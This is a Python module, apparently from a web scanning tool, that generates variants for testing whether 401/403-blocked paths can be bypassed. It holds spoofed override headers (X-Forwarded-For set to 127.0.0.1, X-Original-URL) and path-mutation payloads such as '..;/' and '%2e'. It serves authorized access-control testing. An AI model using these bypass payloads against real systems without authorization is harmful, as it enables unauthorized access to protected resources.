"""Request-level evasion for 401/403 bypass testing.

When a path is blocked (401/403) it is often not *really* protected — the control
is a naive front-door rule that a reshaped request walks straight past. This
module generates the standard, well-known bypass variants (path normalisation
tricks and override headers) so content discovery can test whether a "forbidden"
path is actually reachable. A variant that turns a 403 into a 200 is a reportable
access-control finding.

These are detection techniques for authorized testing, not exploitation: each
variant is a single benign GET; nothing is mutated server-side.
"""

from __future__ import annotations

from collections.abc import Iterator

# Override headers some stacks honour for internal routing / trusted sources.
_BYPASS_HEADERS: list[dict[str, str]] = [
    {"X-Forwarded-For": "127.0.0.1"},
    {"X-Forwarded-For": "localhost"},
    {"X-Real-IP": "127.0.0.1"},
    {"X-Originating-IP": "127.0.0.1"},
    {"X-Remote-IP": "127.0.0.1"},
    {"X-Client-IP": "127.0.0.1"},
    {"X-Host": "localhost"},
    {"X-Forwarded-Host": "localhost"},
    {"X-Custom-IP-Authorization": "127.0.0.1"},
]


def path_mutations(path: str) -> list[str]:
    """Return path spellings that commonly slip past front-door path rules."""
    p = path.strip("/")
    variants = {
        f"/{p}",
        f"/{p}/",
        f"/{p}/.",
        f"//{p}//",
        f"/./{p}",
        f"/{p}%20",
        f"/{p}%09",
        f"/{p}?",
        f"/{p}#",
        f"/{p}..;/",
        f"/{p};/",
        f"/{p}.json",
        f"/%2e/{p}",
        f"/{p}/..;/",
        f"/{p.upper()}",
        f"/{_title_first(p)}",
    }
    # Drop the identity spelling; a caller already tried the plain path.
    variants.discard(f"/{p}")
    return sorted(variants)


def _title_first(p: str) -> str:
    return p[:1].upper() + p[1:] if p else p


def header_bypasses(original_path: str) -> Iterator[dict[str, str]]:
    """Yield override-header sets to try against the original path."""
    yield from _BYPASS_HEADERS
    # URL-override headers point the app at the real path behind the gate.
    yield {"X-Original-URL": f"/{original_path.strip('/')}"}
    yield {"X-Rewrite-URL": f"/{original_path.strip('/')}"}
